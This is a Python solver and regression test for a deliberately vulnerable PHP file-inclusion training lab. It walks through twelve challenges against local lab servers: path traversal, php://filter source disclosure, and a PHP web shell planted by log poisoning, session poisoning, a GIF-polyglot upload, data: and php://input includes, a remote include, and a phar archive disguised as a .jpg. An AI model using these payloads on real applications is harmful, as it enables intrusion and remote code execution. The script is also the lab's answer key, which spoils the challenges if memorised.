#!/usr/bin/env python3
"""Solves every challenge of the file inclusion lab the intended way, over HTTP only.

    python3 labs/file-inclusion/tests/solve.py                  # all twelve
    python3 labs/file-inclusion/tests/solve.py stats postcards  # only these

It is the lab's regression test and, read top to bottom, a compact walkthrough. Spoilers.
"""
import base64
import io
import os
import re
import sys
import time
import zipfile

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "..", "tests"))
from labkit import Client, FLAG_RE  # noqa: E402

LAB = "file-inclusion"
APP = os.environ.get("LFI_APP_URL", "http://127.0.0.1:8260")
EXPLOIT = os.environ.get("LFI_EXPLOIT_URL", "http://localhost:8261")
URLS = [APP, EXPLOIT]

SHELL = "<?php system($_GET[0]); ?>"          # no quotes inside: it survives logs and sessions
web = Client(APP)


def need(condition, message):
    if not condition:
        raise AssertionError(message)


def show(section, client=None, **params):
    """The page of a section with these parameters in the address."""
    return (client or web).get("/" + section, params=params).text


def one_flag(text, what):
    found = set(FLAG_RE.findall(text))
    need(len(found) == 1, "%s: expected one flag, found %d in %r" % (what, len(found), text[-300:]))
    return found.pop()


def run(section, where, command, client=None):
    """Runs a command through a shell that is already in place: `where` is the parameter that includes it."""
    return show(section, client, **dict(where, **{"0": command}))


def hidden_key(section, where, client=None):
    """The last six keys are in a file with a random name: it takes a command to find it and read it."""
    need(re.search(r"key-[0-9a-f]{12}\.txt", run(section, where, "ls", client)), "%s: a listing of the folder should show the key file" % section)
    return one_flag(run(section, where, "cat key-*.txt", client), section)


def upload(section, filename, content, kind="image/jpeg"):
    """Sends a file to the upload form of a section. Returns (stored name or None, the page that came back)."""
    boundary = "----cairn" + os.urandom(8).hex()
    body = ("--%s\r\nContent-Disposition: form-data; name=\"picture\"; filename=\"%s\"\r\nContent-Type: %s\r\n\r\n" % (boundary, filename, kind)).encode() \
        + content + ("\r\n--%s--\r\n" % boundary).encode()
    reply = web.request("POST", "/" + section, data=body, headers={"Content-Type": "multipart/form-data; boundary=" + boundary})
    stored = re.search(r"[?&](?:added|picture)=([a-f0-9]{8}\.\w+)", reply.url)
    return (stored.group(1) if stored else None), reply.text


# 1 ---------------------------------------------------------------------------------------
def guide():
    """pages/ is put in front of the name and nothing is checked: ../ walks out of it."""
    need("coast path" in show("guide"), "the guide should show a trail")
    need("root:x:0:0" in show("guide", page="../../../../etc/passwd"), "any file of the system should be readable")
    return one_flag(show("guide", page="../secret.txt"), "guide")


# 2 ---------------------------------------------------------------------------------------
def maps():
    """".." is refused, but a path that starts with / does not need it."""
    need("cannot contain" in show("maps", sheet="../secret.txt"), "a path with .. should be refused")
    return one_flag(show("maps", sheet="/srv/cairn/maps/secret.txt"), "maps")


# 3 ---------------------------------------------------------------------------------------
def lang():
    """../ is removed once: ....// becomes ../ when that happens."""
    need("FLAG{" not in show("lang", lang="../secret.txt"), "a plain ../ should be removed")
    return one_flag(show("lang", lang="....//secret.txt"), "lang")


# 4 ---------------------------------------------------------------------------------------
def huts():
    """The check runs on the name decoded once, and the name is decoded again afterwards."""
    need("cannot contain" in show("huts", hut="../secret.txt"), "a path with .. should be refused")
    return one_flag(show("huts", hut="%2e%2e%2fsecret.txt"), "huts")      # the client encodes the % signs: %252e


# 5 ---------------------------------------------------------------------------------------
def gear():
    """The path has to start with the right folder. It does: and then it leaves."""
    need("nowhere else" in show("gear", list="/srv/cairn/gear/secret.txt"), "a path outside lists/ should be refused")
    return one_flag(show("gear", list="/srv/cairn/gear/lists/../secret.txt"), "gear")


# 6 ---------------------------------------------------------------------------------------
def news():
    """include runs config.php, which prints nothing. php://filter hands it over as base64 instead."""
    need("FLAG{" not in show("news", issue="config"), "including config.php should run it, not show it")
    need("Failed to open stream" in show("news", issue="../../../../etc/passwd"), "the .php that is added should get in the way")
    page = show("news", issue="php://filter/convert.base64-encode/resource=config")
    blob = max(re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", page), key=len)
    return one_flag(base64.b64decode(blob).decode(), "news")


# 7 ---------------------------------------------------------------------------------------
def stats():
    """The web server's log can be included, and the User-Agent is written in it as it comes."""
    log = {"report": "../../../../var/log/cairn/access.log"}
    need("open_basedir restriction" in show("stats", report="../../../../etc/passwd"), "this section should be confined to two folders")
    Client(APP, agent=SHELL).get("/about")
    return hidden_key("stats", log)


# 8 ---------------------------------------------------------------------------------------
def badges():
    """The trail name is kept in the session file, and the session file can be included."""
    me = Client(APP)
    me.post("/badges", {"name": SHELL})
    session = next(cookie.value for cookie in me.jar if cookie.name == "PHPSESSID")
    return hidden_key("badges", {"badge": "../../../../var/lib/cairn/sessions/sess_" + session}, me)


# 9 ---------------------------------------------------------------------------------------
def photos():
    """A GIF by its name and its first bytes, a PHP file by what comes after them."""
    need("Pictures only" in upload("photos", "shell.php", SHELL.encode())[1], "a .php upload should be refused")
    need("does not start like" in upload("photos", "shell.gif", SHELL.encode())[1], "a picture that is not one should be refused")
    name, _ = upload("photos", "cairn.gif", b"GIF89a" + SHELL.encode(), "image/gif")
    need(name, "a GIF should be accepted")
    need(SHELL in web.get("/photos/uploads/" + name).text, "an upload should be served as a file, not run")
    return hidden_key("photos", {"album": "../uploads/" + name})


# 10 --------------------------------------------------------------------------------------
def themes():
    """Remote includes are on and only http and ftp addresses are refused: data: carries the code in the address."""
    need("not loaded" in show("themes", theme=EXPLOIT + "/x"), "an http address should be refused")
    code = "data:text/plain;base64," + base64.b64encode(SHELL.encode()).decode()
    posted = web.request("POST", "/themes?theme=php://input&0=id", data=SHELL.encode(), headers={"Content-Type": "text/plain"})
    need("uid=" in posted.text and "ca_themes" in posted.text, "php://input should work as well")
    return hidden_key("themes", {"theme": code})


# 11 --------------------------------------------------------------------------------------
def notices():
    """Only web addresses are accepted, and they are included: the code comes from the exploit server."""
    need("starts with http" in show("notices", **{"from": "data:text/plain," + SHELL}), "anything but a web address should be refused")
    server = Client(EXPLOIT)
    path = "/notice-%s.txt" % os.urandom(3).hex()
    server.post("/_/save", {"path": path, "body": SHELL}, headers={"Accept": "application/json"})
    try:
        return hidden_key("notices", {"from": EXPLOIT + path})
    finally:
        server.post("/_/delete", {"path": path}, headers={"Accept": "application/json"})
        server.post("/_/clear", headers={"Accept": "application/json"})


# 12 --------------------------------------------------------------------------------------
def postcards():
    """.php is added, remote includes are off, and uploads must be called .jpg. An archive called .jpg with a .php inside, read with phar://"""
    for refused in ("php://filter/convert.base64-encode/resource=cards/summit", "data:text/plain," + SHELL, EXPLOIT + "/x"):
        need("not a card" in show("postcards", card=refused), "%r should be refused" % refused)
    need("Pictures only" in upload("postcards", "x.php", SHELL.encode())[1], "a .php upload should be refused")
    archive = io.BytesIO()
    with zipfile.ZipFile(archive, "w", zipfile.ZIP_DEFLATED) as packed:
        packed.writestr("x.php", SHELL)
    name, _ = upload("postcards", "front.jpg", archive.getvalue())
    need(name, "a file called .jpg should be accepted")
    return hidden_key("postcards", {"card": "phar://uploads/%s/x" % name})


CHALLENGES = [
    ("guide", guide), ("maps", maps), ("lang", lang), ("huts", huts), ("gear", gear), ("news", news),
    ("stats", stats), ("badges", badges), ("photos", photos), ("themes", themes), ("notices", notices), ("postcards", postcards),
]


# What must NOT work: a section must not give away another section's key.
def isolation():
    problems = []
    everything = "cat /srv/cairn/*/secret.txt /srv/cairn/*/key-*.txt /srv/cairn/news/config.php /var/lib/websec/seed/* 2>&1"
    for section, path in (("guide", "../../maps/secret.txt"), ("guide", "../../news/config.php"), ("guide", "../../../../var/log/cairn/access.log"),
                          ("guide", "../../../../var/lib/websec/seed/guide")):
        if FLAG_RE.search(show("guide", page=path)) or "system(" in show("guide", page=path):
            problems.append("%s reads %s" % (section, path))
    code = "data:text/plain;base64," + base64.b64encode(SHELL.encode()).decode()
    found = set(FLAG_RE.findall(run("themes", {"theme": code}, everything)))
    if len(found) != 1:
        problems.append("a command run by themes reads %d keys instead of its own" % len(found))
    Client(APP, agent=SHELL).get("/about")
    found = set(FLAG_RE.findall(run("stats", {"report": "../../../../var/log/cairn/access.log"}, everything)))
    if len(found) != 1:
        problems.append("a command run by stats reads %d keys instead of its own" % len(found))
    for section, where in (("badges", {"badge": "../../../../var/log/cairn/access.log"}), ("photos", {"album": "../../../../var/log/cairn/access.log"}),
                           ("news", {"issue": "data:text/plain," + SHELL + "#"}), ("postcards", {"card": "uploads/../../photos/uploads/x"})):
        if "uid=" in run(section, where, "id"):
            problems.append("%s runs code by a way that belongs to another section" % section)
    if not os.environ.get("WEBSEC_HARNESS"):
        if "hashes" in run("themes", {"theme": code}, "cat /run/websec/registry/*.json 2>&1"):
            problems.append("a section can read the hub's registry")
    return problems


def solve_all(only=None):
    """Returns (challenge, flag, seconds, error) rows, plus one row per isolation problem."""
    results = []
    for slug, solver in CHALLENGES:
        if only and slug not in only:
            continue
        started = time.monotonic()
        try:
            flag = solver()
            error = None if flag and FLAG_RE.fullmatch(flag) else "no flag came back"
        except Exception as problem:  # noqa: BLE001
            flag, error = None, "%s: %s" % (type(problem).__name__, problem)
        results.append((slug, flag, time.monotonic() - started, error))
    if not only:
        try:
            problems = isolation()
        except Exception as problem:  # noqa: BLE001
            problems = ["%s: %s" % (type(problem).__name__, problem)]
        for problem in problems:
            results.append(("isolation", None, 0.0, problem))
    return results


if __name__ == "__main__":
    rows = solve_all(set(sys.argv[1:]) or None)
    for slug, flag, seconds, error in rows:
        print("%-4s %-12s %5.1fs  %s" % ("ok" if not error else "FAIL", slug, seconds, flag or error))
    sys.exit(1 if any(row[3] for row in rows) else 0)
